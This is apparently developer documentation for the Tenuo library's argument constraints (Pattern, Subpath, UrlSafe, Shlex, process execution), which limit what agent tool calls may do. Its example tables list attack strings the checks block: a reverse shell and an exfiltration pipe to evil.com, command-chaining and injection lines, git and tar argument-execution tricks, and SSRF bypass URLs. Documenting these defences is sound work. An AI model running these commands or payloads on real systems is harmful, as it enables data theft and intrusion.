---
title: Constraints
description: How to use constraints to scope authority precisely
---

# Tenuo Constraints

> How to use constraints to scope authority precisely.

---

## Tool arguments must retain their meaning at execution

Structured arguments and a valid proof-of-possession signature do not make an
argument safe for the program that consumes it. For example, a `kubectl` resource
name such as `--filename=/tmp/fixture.yaml` can be interpreted as an option rather
than a name. [CVE-2026-134817's upstream fix](https://github.com/Flux159/mcp-server-kubernetes/pull/390)
rejects flag-shaped values in positional operand fields.

Use field-specific constraints that describe valid resource names, and enforce
runtime input validation in the tool handler. A broad wildcard does not provide
this protection. Reject invalid operands before invoking the executor. Do not
apply a global ban on dash-prefixed strings: other fields may legitimately
contain them.

Perform application normalization before signing and authorization, then execute
the verified arguments without further rewriting. Canonical serialization binds
the supplied values; it does not model a downstream command's option parser.
Passing an argument array with `shell=False` or using `execve()` avoids shell
interpretation but does not stop the executable from interpreting options.

The synthetic MCP boundary tests in
`tenuo-python/tests/security/test_mcp_argument_boundary.py` exercise explicit
operand constraints, unchanged argument forwarding, and proof-of-possession
binding with a recording executor. They do not replace upstream server tests or
validate a complete Kubernetes input schema.

## Overview

Constraints are key-value pairs that restrict what a warrant authorizes. When a tool is invoked, Tenuo checks that the arguments satisfy the warrant's constraints.

```python
from tenuo import Warrant, Subpath, Pattern, Range, guard

# Create warrant with per-tool constraints
warrant = (Warrant.mint_builder()
    .capability("read_file",
        path=Subpath("/data"),
        max_size=Range.max_value(1000))
    .holder(worker_pubkey)
    .ttl(3600)
    .mint(key))

# Tool invocation checks constraints
@guard(tool="read_file")
def read_file(path: str):
    # This code only runs if path matches the warrant constraint
    with open(path) as f:
        return f.read()[:1000]
```

---

## Closed-World Mode (Trust Cliff)

When you define **any** constraint on a tool, Tenuo activates **closed-world mode** for that capability: arguments not explicitly constrained are **rejected by default**.

This is a security feature - once you start defining what's allowed, Tenuo assumes you want strict enforcement.

### The Trust Cliff

| Constraint State | Behavior |
|------------------|----------|
| **No constraints** (empty) | OPEN: Any arguments allowed |
| **≥1 constraint defined** | CLOSED: Unknown arguments rejected |
| **`_allow_unknown=True`** | Explicit opt-out from closed-world |
| **`_optional=["name"]`** | A listed argument may be left out; its constraint applies when it is supplied |

### Example

```python
from tenuo import Warrant, Pattern

# One constraint - unknown fields rejected
warrant = (Warrant.mint_builder()
    .capability("api_call", url=Pattern("https://api.example.com/*"))
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# This FAILS - 'timeout' is not in the constraint set
api_call(url="https://api.example.com/v1", timeout=30)
# Error: "unknown field not allowed (zero-trust mode)"
```

### Opt-Out with `_allow_unknown`

Use `_allow_unknown=True` to explicitly allow unconstrained fields:

```python
# Opt-out: allow unknown fields
warrant = (Warrant.mint_builder()
    .capability("api_call",
        url=Pattern("https://api.example.com/*"),
        _allow_unknown=True)
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# This SUCCEEDS - 'timeout' is allowed through
api_call(url="https://api.example.com/v1", timeout=30)
```

### Explicitly Allow Specific Fields

Use `Wildcard()` to allow any value for a specific field while keeping closed-world mode:

```python
from tenuo import Warrant, Pattern, Wildcard

# Constrain 'url', allow any 'timeout', reject other unknown fields
warrant = (Warrant.mint_builder()
    .capability("api_call",
        url=Pattern("https://api.example.com/*"),
        timeout=Wildcard())  # Any value OK
    .holder(key.public_key)
    .ttl(3600)
    .mint(key))

# ALLOWED - both fields are constrained
api_call(url="https://api.example.com/v1", timeout=30)

# BLOCKED - 'retries' is unknown
api_call(url="https://api.example.com/v1", timeout=30, retries=3)
```

> [!IMPORTANT]
> **`_allow_unknown` is NOT inherited during attenuation.**
>
> When you delegate (attenuate) a warrant, the child defaults to closed-world mode even if the parent had `_allow_unknown=True`. This prevents privilege escalation through delegation.
>
> ```python
> # Parent: open to unknown fields
> parent = (Warrant.mint_builder()
>     .capability("api_call",
>         url=Pattern("https://*"),
>         _allow_unknown=True)
>     .mint(key))
>
> # Child: defaults to closed (even though parent was open)
> child = (parent.grant_builder()
>     .capability("api_call",
>         url=Pattern("https://api.example.com/*"))
>     .grant(key))
>
> # Child CANNOT enable _allow_unknown if parent had it disabled
> # This would fail: child cannot be more permissive than parent
> ```

---

## Checking a proposed narrowing

Python can check the core's attenuation rules without issuing a warrant:

```python
from tenuo import Exact, OneOf, validate_attenuation

parent = OneOf(["Paris", "Lyon"])
validate_attenuation(parent, Exact("Paris"))  # Returns None
parent.validate_attenuation(Exact("Paris"))  # Same check
validate_attenuation(parent, Exact("Rome"))  # Raises ValueNotInParentSet
```

`validate_attenuation(parent, child)` is also available from `tenuo_core`.
It uses Rust's existing rules and typed exceptions, including cross-type
narrowing such as `Range` to a numeric `Exact`. Checking is conservative:
rejection can mean that the core cannot establish containment. A successful
check covers only the constraint relationship. Warrant issuance and receiving
boundaries still verify delegation, signatures, trusted roots, expiry,
revocation, approvals, and proof of possession as applicable.

Scoped `grant()` and its `preview()` use the same native containment check.
Literal shorthand means `Exact(value)`, including strings containing `*`;
use an explicit `Pattern` when you intend a glob.

## Constraint Types

### Wildcard

Matches anything. The universal superset that can be attenuated to any other constraint type.

```python
from tenuo import Wildcard

# Allows any value
Wildcard()
```

**Use case:** Root warrants that grant broad authority, which can be narrowed later.

```python
# Parent: any query
with mint(Capability("search", query=Wildcard())):
    ...

# Child: narrowed to specific pattern
with grant(Capability("search", query=Pattern("*public*"))):
    ...
```

**Security**: Wildcard can only appear in root warrants. Attenuating to Wildcard is blocked (would re-widen authority).

> [!NOTE]
> `Wildcard()` is different from `Pattern("*")`. See the [Pattern section below](#pattern-glob) for details.

---

### Pattern (Glob)

Matches strings against Unix shell-style glob patterns.

```python
from tenuo import Pattern

# Suffix wildcard - matches paths starting with /data/
Pattern("/data/*")

# Prefix wildcard - matches any string ending with @company.com
# Not for recipient fields: * also matches "," ";" "<" and "@", so
# "eve@evil.com,bob@company.com" matches. Use an anchored Regex there.
Pattern("*@company.com")

# Middle wildcard - matches specific file in any subdirectory
Pattern("/data/*/config.yaml")

# Single character - matches file1.txt, fileA.txt, etc.
Pattern("file?.txt")

# Character class - matches env-prod, env-staging, env-dev
Pattern("env-[psd]*")

# Exact match (no wildcard)
Pattern("specific-value")
```

**Supported Glob Syntax:**

| Syntax | Description | Example |
|--------|-------------|---------|
| `*` | Matches any characters (including none) | `staging-*` matches `staging-web` |
| `?` | Matches exactly one character | `file?.txt` matches `file1.txt` |
| `[abc]` | Matches any character in set | `[psd]*` matches `prod`, `staging`, `dev` |
| `[!abc]` | Matches any character NOT in set | `[!0-9]*` matches non-numeric start |

**Examples by Wildcard Position:**

| Pattern | Value | Match? | Description |
|---------|-------|--------|-------------|
| `/data/*` | `/data/file.txt` | Yes | Suffix wildcard |
| `/data/*` | `/etc/passwd` | No | Wrong prefix |
| `*@company.com` | `cfo@company.com` | Yes | Prefix wildcard |
| `*@company.com` | `hacker@evil.com` | No | Wrong suffix |
| `/data/*/file.txt` | `/data/reports/file.txt` | Yes | Middle wildcard |
| `/data/*/file.txt` | `/data/reports/other.txt` | No | Filename mismatch |
| `file?.txt` | `file1.txt` | Yes | Single char wildcard |
| `file?.txt` | `file12.txt` | No | Too many chars |

> [!IMPORTANT]
> **Distinction: `Wildcard()` vs `Pattern("*")` vs `"*"`**
>
> These three are **NOT** the same:
>
> 1. **`Wildcard()`** - Universal constraint that can be attenuated to *any* other constraint type (Pattern, Exact, Range, etc.)
> 2. **`Pattern("*")`** - A glob pattern that matches any string, but can only be attenuated to other patterns or Exact
> 3. **`"*"` (string literal)** - Just a regular string value that happens to contain an asterisk
>
> ```python
> # Flexible: Wildcard can become anything
> with mint(Capability("search", query=Wildcard())):
>     with grant(Capability("search", query=Pattern("/data/*"))):  # OK
>         ...
>     with grant(Capability("search", query=Range.max_value(100))):  # OK
>         ...
>
> # Limited: Pattern can only narrow to other patterns or exact values
> with mint(Capability("search", query=Pattern("*"))):
>     with grant(Capability("search", query=Pattern("/data/*"))):  # OK (simple prefix)
>         ...
>     with grant(Capability("search", query=Exact("specific"))):  # OK
>         ...
>     with grant(Capability("search", query=Range.max_value(100))):  # FAILS - Type mismatch
>         ...
> ```
>
> **Best Practice**: Use `Wildcard()` in root warrants for maximum flexibility. Use `Pattern("*")` only if you specifically need glob matching semantics.
>
> **Attenuation Rules for Pattern**:
> - **Suffix wildcard** patterns (`/data/*`) can narrow to longer prefixes (`/data/reports/*`)
> - **Prefix wildcard** patterns (`*@company.com`) can narrow to exact values (`cfo@company.com`)
> - Patterns can always narrow to `Exact()` if the value matches the pattern
> - Complex patterns with multiple wildcards can be narrowed if contained within parent

---

### Exact

Matches exactly one value.

```python
from tenuo import Exact

# Only allows "production"
Exact("production")

# Only allows this specific ID
Exact("user-12345")

# Typed literals, including nested values
Exact(180)
Exact(True)
Exact(None)
Exact({"items": [1, "1", False]})
```

---

### OneOf

Matches any value in a set.

```python
from tenuo import OneOf

# Allows any of these environments
OneOf(["staging", "production", "dev"])

# Allows specific actions
OneOf(["read", "list"])

# A numeric allowlist does not admit numeric strings or booleans
OneOf([1, 2, 3])
```

---

Python's `Exact`, `OneOf`, and `NotOneOf` accept strings, signed 64-bit integers,
floats, booleans, null (`None`), lists, and objects with string keys. Values keep
their types: `1` differs from `True` and `"1"`. Integer and floating-point
spellings of the same numeric value compare equally, so `Exact(1)` also matches
`1.0`. Their `matches`, `contains`, and `allows` convenience methods use the
same typed checks as `satisfies`.

The shared Python `enforce_tool_call` helpers omit top-level `None` arguments
and `None` elements in lists from their constraint view. Policies used with
those helpers must match that normalized view. Native constraint checks and
`Authorizer` preserve null values.

### Range

Constrains numeric values to a range.

```python
from tenuo import Range

# 0 to 100 (inclusive)
Range(min=0, max=100)

# At most 1000
Range.max_value(1000)

# At least 10
Range.min_value(10)
```

> [!WARNING]
> **Precision Limit**: Bounds are stored as 64-bit floats, so a bound larger than 2^53 (9,007,199,254,740,992) may not be exactly the number you wrote. An integer argument is compared with the stored bound exactly, without rounding.
>
> **For Snowflake IDs or large 64-bit integers**, use `Exact` or `Pattern` constraints on their string representation instead. Do not use `Range` for values > 2^53.

**Examples:**

| Range | Value | Match? |
|-------|-------|--------|
| `Range.max_value(100)` | `50` | Yes |
| `Range.max_value(100)` | `150` | No |
| `Range(min=10, max=50)` | `25` | Yes |
| `Range(min=10, max=50)` | `5` | No |

---

### Cidr

Constrains IP addresses to a network range using CIDR notation. Supports both IPv4 and IPv6.

```python
from tenuo import Cidr

# IPv4 networks
Cidr("10.0.0.0/8")        # 10.x.x.x
Cidr("192.168.0.0/16")    # 192.168.x.x
Cidr("192.168.1.0/24")    # 192.168.1.x

# IPv6 networks
Cidr("2001:db8::/32")
```

**Examples:**

| Cidr | IP | Match? |
|------|-----|--------|
| `Cidr("10.0.0.0/8")` | `"10.1.2.3"` | Yes |
| `Cidr("10.0.0.0/8")` | `"192.168.1.1"` | No |
| `Cidr("192.168.1.0/24")` | `"192.168.1.100"` | Yes |
| `Cidr("192.168.1.0/24")` | `"192.168.2.1"` | No |

**Use case:** Restrict API calls to internal networks, validate source IPs.

```python
from tenuo import Warrant, ConstraintSet, Cidr

# Only allow requests from internal network
cs = ConstraintSet()
cs.insert("source_ip", Cidr("10.0.0.0/8"))

warrant = (Warrant.mint_builder()
    .capability("api_call", cs)
    .holder(kp.public_key)
    .ttl(3600)
    .mint(kp))
```

**Attenuation:** Child CIDR must be a subnet of parent.

```python
# Parent: 10.0.0.0/8 (all 10.x.x.x)
parent = Cidr("10.0.0.0/8")

# Valid child: 10.1.0.0/16 (narrower)
child = Cidr("10.1.0.0/16")  # OK - Subnet of parent

# Invalid child: 192.168.0.0/16 (different network)
child = Cidr("192.168.0.0/16")  # FAILS - Not a subnet
```

---

### UrlPattern

Validates URLs against scheme, host, port, and path patterns. Provides structured URL validation with proper parsing and normalization - safer than using `Pattern` or `Regex` for URL matching.

```python
from tenuo import UrlPattern

# Match HTTPS URLs to specific host
UrlPattern("https://api.example.com/*")

# Any scheme (HTTP or HTTPS)
UrlPattern("*://api.example.com/*")

# Wildcard subdomain
UrlPattern("https://*.example.com/*")

# Specific port
UrlPattern("https://api.example.com:8443/*")

# Specific path prefix
UrlPattern("https://api.example.com/api/v1/*")
```

**Pattern Components:**

| Component | Syntax | Description |
|-----------|--------|-------------|
| Scheme | `https://`, `*://` | Required. Use `*` for any scheme. |
| Host | `api.example.com`, `*.example.com` | Required. Supports `*` prefix for subdomains. |
| Port | `:8443` | Optional. Omit for default port. |
| Path | `/api/*`, `/v1/users` | Optional. Supports glob patterns. |

**Examples:**

| Pattern | URL | Match? |
|---------|-----|--------|
| `UrlPattern("https://api.example.com/*")` | `"https://api.example.com/v1/users"` | Yes |
| `UrlPattern("https://api.example.com/*")` | `"http://api.example.com/v1"` | No (wrong scheme) |
| `UrlPattern("https://*.example.com/*")` | `"https://www.example.com/home"` | Yes |
| `UrlPattern("https://*.example.com/*")` | `"https://evil.com/home"` | No (wrong domain) |
| `UrlPattern("https://api.example.com:8443/*")` | `"https://api.example.com:443/v1"` | No (wrong port) |

**Use case:** Restrict API calls to specific endpoints, enforce HTTPS, limit to trusted domains.

```python
from tenuo import Warrant, ConstraintSet, UrlPattern

# Only allow HTTPS calls to internal API
cs = ConstraintSet()
cs.insert("endpoint", UrlPattern("https://api.internal.com/v1/*"))

warrant = (Warrant.mint_builder()
    .capability("api_call", cs)
    .holder(kp.public_key)
    .ttl(3600)
    .mint(kp))
```

**Attenuation Rules:**

- **Scheme**: Can narrow (any -> https) but not widen (https -> http)
- **Host**: Can narrow (*.example.com -> api.example.com) but not widen
- **Port**: Can add restriction but not remove
- **Path**: Can narrow (/api/* -> /api/v1/*) but not widen. A path with no wildcard matches only itself, so it narrows only to itself (/api does not narrow to /api/v1)

```python
# Parent: any subdomain, any path
parent = UrlPattern("https://*.example.com/*")

# Valid children
child = UrlPattern("https://api.example.com/*")       # OK - Specific host
child = UrlPattern("https://api.example.com/v1/*")    # OK - Specific host + path

# Invalid children
child = UrlPattern("http://api.example.com/*")        # FAILS - Different scheme
child = UrlPattern("https://*.other.com/*")           # FAILS - Different domain
```

---

### Subpath

Secure path containment constraint that prevents path traversal attacks. This is a **lexical** check - it normalizes `.` and `..` components without filesystem access.

```python
from tenuo import Subpath

# Basic usage
constraint = Subpath("/data")

# Path checks
constraint.contains("/data/file.txt")       # True
constraint.contains("/data/subdir/file.txt")  # True
constraint.contains("/data/../etc/passwd")  # False (traversal blocked)
constraint.contains("/etc/passwd")          # False (not under /data)

# Options
Subpath("/data", case_sensitive=False)  # Windows compatibility
Subpath("/data", allow_equal=False)     # Require strictly under root
```

**Security Features:**

- Normalizes `.` and `..` components (lexically, no I/O)
- Rejects null bytes (C string terminator attack)
- Requires absolute paths
- Optionally case-insensitive (Windows compatibility)
- Does **NOT** follow symlinks (stateless validation)

**Examples:**

| Subpath | Path | Contains? |
|---------|------|-----------|
| `Subpath("/data")` | `/data/file.txt` | Yes |
| `Subpath("/data")` | `/data/subdir/file.txt` | Yes |
| `Subpath("/data")` | `/data` | Yes (allow_equal=true) |
| `Subpath("/data")` | `/data/../etc/passwd` | No (normalized to /etc) |
| `Subpath("/data")` | `/etc/passwd` | No |
| `Subpath("/data")` | `data/file.txt` | No (relative path) |

`Subpath.matches()` and warrant matching also accept a list of absolute path
strings. Every item must match; mixed types and nested lists fail. Empty lists
match, so executors must supply actual implicit paths when callers omit them
(`tenuo.process` uses the working directory). `contains()` remains a scalar
path check.

**Attenuation:** Child root must be contained within parent root. A Subpath can
also narrow to `Subset` of contained path strings or `Exact` of a contained path
string/list. The same rules apply in Rust, Python, and TypeScript.

```python
# Parent: /data
parent = Subpath("/data")

# Valid child: /data/reports (narrower)
child = Subpath("/data/reports")  # OK

# Invalid child: /other (not under parent)
child = Subpath("/other")  # FAILS
```

> [!NOTE]
> **Symlink Handling**
>
> This constraint does NOT resolve symlinks. This is intentional for distributed systems where the file may be on a different machine than the validator. Opening the file is a separate step at the executor. See [Defense in Depth](#defense-in-depth-file-paths).

**Error Handling:**

```python
# Invalid root raises ValueError
Subpath("relative/path")  # ValueError: invalid path 'relative/path': root must be an absolute path

# Non-string arguments raise TypeError (type-safe validation)
constraint = Subpath("/data")
constraint.contains(123)   # TypeError
constraint.contains(None)  # TypeError
```

**Path Normalization:**

- Double slashes are collapsed: `//data//file.txt` --> `/data/file.txt`
- Trailing slashes are preserved in root but ignored in matching
- `.` and `..` are resolved lexically (no filesystem access)

---

### UrlSafe

SSRF-safe URL constraint that blocks dangerous URLs by default.

```python
from tenuo import UrlSafe

# Secure defaults - blocks known SSRF vectors
constraint = UrlSafe()
constraint.is_safe("https://api.github.com/repos")  # True
constraint.is_safe("http://169.254.169.254/")       # False (metadata)
constraint.is_safe("http://127.0.0.1/")             # False (loopback)
constraint.is_safe("http://10.0.0.1/")              # False (private IP)

# Domain allowlist - only specific domains allowed
constraint = UrlSafe(allow_domains=["api.github.com", "*.googleapis.com"])

# Domain denylist - block specific domains (deny wins over allow on overlap)
constraint = UrlSafe(
    allow_domains=["*.example.com"],
    deny_domains=["evil.example.com"],
)

# deny_domains also works against IP addresses (matched as strings)
constraint = UrlSafe(deny_domains=["169.254.169.254"])

# Custom configuration
constraint = UrlSafe(
    allow_schemes=["https"],           # HTTPS only
    block_private=True,                # Block 10.x, 172.16.x, 192.168.x, 100.64.x, fc00::/7, ...
    block_loopback=True,               # Block 127.x, ::1, 0.0.0.0, ::, localhost
    block_metadata=True,               # Block cloud metadata endpoints
    block_internal_tlds=True,          # Block .internal, .local, .svc, .default, etc.
)
```

**Security Features:**

- Validates URL scheme (default: http, https)
- Blocks private IPs (RFC 1918, RFC 6598 shared space, benchmarking, IPv6 unique-local, link-local and site-local)
- Blocks loopback (127.x, ::1, localhost) and the unspecified addresses (0.0.0.0, ::)
- Blocks cloud metadata endpoints (169.254.169.254, metadata.google.internal)
- Blocks reserved ranges: everything the IANA special-purpose registries mark as not globally reachable, such as multicast, documentation and class E
- Blocks IP encoding bypasses (decimal, hex, octal, IPv6-mapped)
- Judges an IPv6 address that carries an IPv4 address (IPv4-mapped, IPv4-compatible, 6to4, NAT64, Teredo) by the IPv4 address too
- Treats a fully-qualified name (`localhost.`) as the same name as `localhost` for every host policy
- `deny_domains` explicitly blocks domains/IPs (checked for both hostnames and IPs; deny wins over allow on overlap)
- Decodes URL-encoded hostnames
- Optional domain allowlist for maximum restriction

**SSRF Vectors Blocked:**

| Attack Vector | Example | Blocked? |
|---------------|---------|----------|
| AWS Metadata | `http://169.254.169.254/` | Yes |
| Loopback | `http://127.0.0.1/` | Yes |
| Private IP | `http://10.0.0.1/` | Yes |
| Decimal IP | `http://2130706433/` (=127.0.0.1) | Yes |
| Hex IP | `http://0x7f000001/` | Yes |
| Octal IP | `http://0177.0.0.1/` | Yes |
| IPv6 Mapped | `http://[::ffff:127.0.0.1]/` | Yes |
| IPv4-Compatible IPv6 | `http://[::127.0.0.1]/` | Yes |
| URL Encoded | `http://%31%32%37%2e%30%2e%30%2e%31/` | Yes |
| File Scheme | `file:///etc/passwd` | Yes |
| localhost | `http://localhost/` | Yes |
| Fully-qualified name | `http://localhost./` | Yes |
| IPv6 unspecified | `http://[::]/` | Yes |
| 6to4 / NAT64 wrapper | `http://[64:ff9b::a9fe:a9fe]/` (=169.254.169.254) | Yes |
| Shared address space | `http://100.64.0.1/` | Yes |

**Attenuation:** Child must be at least as restrictive as parent.

```python
# Parent: default SSRF protection
parent = UrlSafe()

# Valid child: stricter (domain allowlist)
child = UrlSafe(allow_domains=["api.github.com"])  # OK

# Invalid child: less restrictive
child = UrlSafe(block_private=False)  # FAILS
```

> [!NOTE]
> **DNS Resolution**
>
> This constraint does NOT perform DNS resolution. This is intentional - DNS resolution is I/O that can block, fail, or be manipulated (DNS rebinding). `UrlSafe` protects literal IPs and URL/host policy, but the HTTP execution layer must still validate every resolved address (including redirects) and connect to that validated address without resolving the hostname again. For Python, `url_jail` is one execution-layer option.

> [!IMPORTANT]
> **IPv6 Address Handling**
>
> UrlSafe blocks several IPv6-based bypass attempts:
> - **IPv6-mapped IPv4**: `[::ffff:127.0.0.1]` --> blocked (normalized to 127.0.0.1)
> - **IPv4-compatible IPv6**: `[::127.0.0.1]` --> blocked (deprecated format but still parsed by some libraries)
> - **IPv6 loopback and unspecified**: `[::1]`, `[::]` --> blocked
> - **Transition addresses**: 6to4 `2002::/16`, NAT64 `64:ff9b::/96` and Teredo `2001::/32` --> judged by the IPv4 address they carry; local-use NAT64 `64:ff9b:1::/48` --> blocked when `block_private=True`
> - **IPv6 private ranges**: `fc00::/7`, `fe80::/10`, `fec0::/10` --> blocked when `block_private=True`
> - **IPv6 reserved ranges**: multicast `ff00::/8`, documentation and other non-global IANA ranges --> blocked when `block_reserved=True`

> [!NOTE]
> **Octal IP Normalization**
>
> The URL parser normalizes octal-notation IPs before validation:
> - `010.0.0.1` --> normalized to `8.0.0.1` (octal 010 = decimal 8)
> - `0177.0.0.1` --> normalized to `127.0.0.1` --> blocked as loopback
> - `012.0.0.1` --> normalized to `10.0.0.1` --> blocked as private
>
> This provides defense-in-depth: attackers trying to use `010.0.0.1` to access `10.0.0.1` get `8.0.0.1` instead.

> [!TIP]
> **Best Practice: Use Domain Allowlists**
>
> For maximum security, use `allow_domains` to restrict URLs to specific trusted domains:
> ```python
> constraint = UrlSafe(allow_domains=["api.github.com", "*.googleapis.com"])
> ```
> This eliminates IP-based bypass attempts entirely and is the recommended approach for production use.

**Error Handling:**

```python
# Non-string arguments raise TypeError (type-safe validation)
constraint = UrlSafe()
constraint.is_safe(123)   # TypeError
constraint.is_safe(None)  # TypeError

# Invalid/malformed URLs return False (safe default)
constraint.is_safe("")           # False
constraint.is_safe("not-a-url")  # False
```

---

### Shlex

Checks a command string against a binary allowlist and a defined subset of POSIX
shell syntax. Every SDK uses the same core tokenizer for matching, explanations,
and attenuation. The check does not execute the command, resolve the executable,
or identify the resources the program will access.

```python
from tenuo import Shlex

# Allow only specific binaries
constraint = Shlex(allow=["ls", "cat", "grep"])

constraint.matches("ls -la /tmp")           # True
constraint.matches("cat file.txt")          # True
constraint.matches("ls -la; rm -rf /")      # False (operator blocked)
constraint.matches('ls "foo; bar"')         # True (quoted semicolon is literal)
Shlex(allow=["echo"]).matches('echo ";"')    # True (a quoted operator is an argument)
constraint.matches("ls -la # note")         # True (literal # with no operators)
constraint.matches("ls #; rm")              # False (# is a word character, so ; is still blocked)
constraint.matches("ls foo#; rm -rf /")     # False (# inside a word does not hide ;)
constraint.matches("./ls,evil -la")         # False (the command name is ./ls,evil)
constraint.matches("echo $(whoami)")        # False (command substitution)
constraint.matches('echo "$HOME"')          # False ($ expands inside double quotes)
constraint.matches("ls $HOME")              # False (variable expansion)
constraint.matches("rm -rf /")              # False (rm not in allowlist)
```

`#` is an ordinary word character, never a comment, so an operator after `#` is still rejected. Each `allow` entry matches the command word literally: `allow=["ls"]` matches `ls` only (not `/usr/bin/ls`, `./ls`, or `/tmp/attacker/ls`), and any command word containing `..` is rejected.

A quoted or backslash-escaped operator is a literal argument, so `find . -exec rm {} \;` passes this check. `find` still runs the argument. That is the semantic gap in the warning below. `Shlex.check(command)` returns the same decision the warrant uses, including the reason.

**Security Features:**

| Attack | Example | Blocked? |
|--------|---------|----------|
| Command chaining | `ls; rm -rf /` | Yes |
| Pipe injection | `cat /etc/passwd \| nc evil.com 80` | Yes |
| Logical operators | `true && rm -rf /` | Yes |
| I/O redirection | `echo pwned > /etc/cron.d/x` | Yes |
| Command substitution | `echo $(whoami)` | Yes |
| Backtick substitution | `` echo `id` `` | Yes |
| Variable expansion | `ls $HOME` | Yes |
| Newline injection | `ls\nrm -rf /` | Yes |
| Unauthorized binary | `nc -e /bin/sh evil.com` | Yes |

> [!NOTE]
> Glob characters (`*`, `?`, `[`) are literal arguments to this check. A
> shell that runs the command may still expand them. Bash may also expand
> `{a,b,c}`; this check keeps that as one word. If you need to restrict file
> access, expose explicit path arguments checked with `Subpath` and execute the
> checked values through a trusted runner.

> [!WARNING]
> **Syntax checks and execution**
>
> `Shlex` can be used in local policies and signed warrants. Its guarantee covers
> command syntax and the command word; each program still interprets its own
> arguments. Some tools interpret arguments as commands:
>
> ```python
> # These pass Shlex but the tool executes the argument:
> "git clone --upload-pack='malicious' repo"
> "tar --checkpoint-action=exec=cmd -xf file.tar"
> "find . -exec rm {} \\;"
> ```
>
> For tools that execute commands, prefer structured operations with explicit
> flags, paths, and working directories, authorize those values, and execute
> them without a shell. Program-specific execution profiles must account for
> options and configuration that run other programs. Filesystem or process
> isolation is needed when the program itself must be confined.

> [!NOTE]
> **Dangerous Binaries**
>
> Even with valid syntax, some binaries are dangerous:
> - `python`, `perl`, `ruby`: arbitrary code execution
> - `nc`, `curl`, `wget`: network access / SSRF
> - `bash`, `sh`, `env`, `xargs`: shell escape
>
> Only allow specific, low-risk binaries like `ls`, `cat`, `head`, `tail`, `wc`, `grep`.

**Error Handling:**

```python
# Non-string arguments raise TypeError
constraint = Shlex(allow=["ls"])
constraint.matches(123)   # False
constraint.matches(None)  # False

# Empty allowlist raises ValueError
Shlex(allow=[])  # ValueError: Shlex requires at least one allowed binary
```


#### Running the authorized command

A check on a command string does not fix what runs: the shell expands braces,
globs and `~` afterwards, and the program reads its own config. For agents that
run commands, give the tool structured arguments and run them with
`tenuo.process` (POSIX only):

```python
from tenuo import OneOf, Subpath, Subset, Warrant
from tenuo.process import GIT, run, run_command

warrant = (Warrant.mint_builder()
    .capability("git",
        subcommand=OneOf(["status", "diff", "log"]),
        flags=Subset(["--short", "--stat", "--oneline"]),
        paths=Subpath("/workspace/repo"),
        cwd=Subpath("/workspace/repo"))
    .holder(agent_key.public_key).ttl(1800).mint(issuer_key))
bound = warrant.bind(agent_key)

run(bound, GIT, subcommand="status", flags=["--short"], cwd="/workspace/repo")  # runs
run(bound, GIT, subcommand="push", cwd="/workspace/repo")                      # AuthorizationDenied

# A tool that takes one string: split once, run that split, never a shell.
run_command(bound, GIT, "git log --oneline", cwd="/workspace/repo")
run_command(bound, GIT, "git status && rm -rf ~", cwd="/workspace/repo")      # AuthorizationDenied
```

- `cwd` and each entry of `paths` (joined to `cwd`, defaulting to `"."` when
  omitted) are resolved with `realpath` before the check, so a symlink cannot
  lead outside the `Subpath`. Because `realpath` resolves paths before `execve`
  rather than pinning file descriptors, the directory ancestry of `cwd` and
  `paths` must not be writable by concurrent untrusted processes.
- argv is exactly the checked values, with program-forced safety flags after
  caller flags and paths after `--`. The environment is fixed by the `Program`;
  nothing is inherited.
- The `GIT` profile supports `status`, `diff`, and `log` and requires Git 2.41+.
  SHA-1 and SHA-256 repositories use their own empty-tree attribute source.
  This is the executor's supported grammar; the warrant must still authorize
  every operation and argument. It stops repository config and
  `.gitattributes` from running programs (`core.fsmonitor`, pagers, external
  diff, textconv, filters), treats pathspecs literally
  (`GIT_LITERAL_PATHSPECS=1`), and turns off network transports
  (`GIT_ALLOW_PROTOCOL=""`). Keep `.git/` out of the agent's file tools, since
  settings there still apply.
- Delegation narrows each field: a smaller `OneOf` of subcommands, a smaller
  `Subset` of flags, a deeper `Subpath`.
- Other programs: `Program(name="rg", env={...})`. The profile only blocks
  what it names, so check the program's own options that run code.

The program profile is trusted application configuration. Its environment and
forced options are copied at construction, and its executable is resolved once
on first use. Keep the executable and its directory ancestry under trusted
control. Agents supply the request, not the profile. `run_command` uses the
shared core tokenizer's successful decision; no second shell parser or shell
expansion runs between authorization and execution. Program profiles define
execution semantics, while authorization continues to come from the warrant.

For approval-gated calls, pass collected signed approvals with
`run(..., approvals=[signed_approval])` (also supported by `run_command`).
Approvals cover the resolved request, including absolute paths and working
directory, and are verified by the ordinary warrant authorization path.

---

### Regex

Matches strings against regular expressions.

```python
from tenuo import Regex

# Matches production-* pattern
Regex(r"^production-[a-z]+$")

# Matches email format
Regex(r"^[a-z]+@company\.com$")
```

> [!WARNING]
> **Attenuation Limitation**
>
> Regex constraints **cannot be narrowed** during attenuation.
>
> ```python
> from tenuo import Warrant, Regex, Exact
>
> # Parent with regex
> parent = (Warrant.mint_builder()
>     .capability("query", env=Regex(r"^(staging|dev)-.*$"))
>     .holder(key.public_key)
>     .ttl(3600)
>     .mint(key))
>
> # Cannot narrow to different regex (even if provably narrower)
> child = (parent.grant_builder()
>     .capability("query", env=Regex(r"^staging-.*$"))  # FAILS
>     .grant(key))
>
> # Can narrow to Exact value (if it matches parent regex)
> child = (parent.grant_builder()
>     .capability("query", env=Exact("staging-web"))  # OK
>     .grant(key))
>
> # Can keep same regex pattern
> child = (parent.grant_builder()
>     .capability("query", env=Regex(r"^(staging|dev)-.*$"))  # OK
>     .grant(key))
> ```
>
> **Workaround**: If you need to narrow regex constraints during delegation:
> 1. Use `Pattern()` instead (supports simple prefix/suffix narrowing)
> 2. Attenuate to `Exact()` for specific values
> 3. Keep the same regex in child warrants

---

### NotOneOf

Excludes specific values (use sparingly - prefer allowlists).

```python
from tenuo import NotOneOf

# Block admin and root
NotOneOf(["admin", "root"])
```

**Security**: Always prefer `OneOf` (allowlist) over `NotOneOf` (denylist). `NotOneOf` can only appear in root warrants or attenuate from another `NotOneOf` or `Wildcard` parent. Attenuating from `OneOf` to `NotOneOf` is **forbidden** because `NotOneOf` accepts values outside the parent's allowlist. To narrow an `OneOf`, use `OneOf(subset)` instead.

An exclusion list judges only the value kinds represented by its entries.
`NotOneOf([1])` accepts other numbers, but rejects booleans, strings, null,
lists, and objects. An empty list judges every supported kind. Non-finite
numbers do not pass exclusions. Adding an exclusion of a new kind during
delegation is rejected because it would admit values of that kind that the
parent rejects.

---

### Contains

List must contain all specified values.

```python
from tenuo import Contains

# List must include both "read" and "write"
Contains(["read", "write"])
```

**Example:**
```python
from tenuo import Warrant, Contains

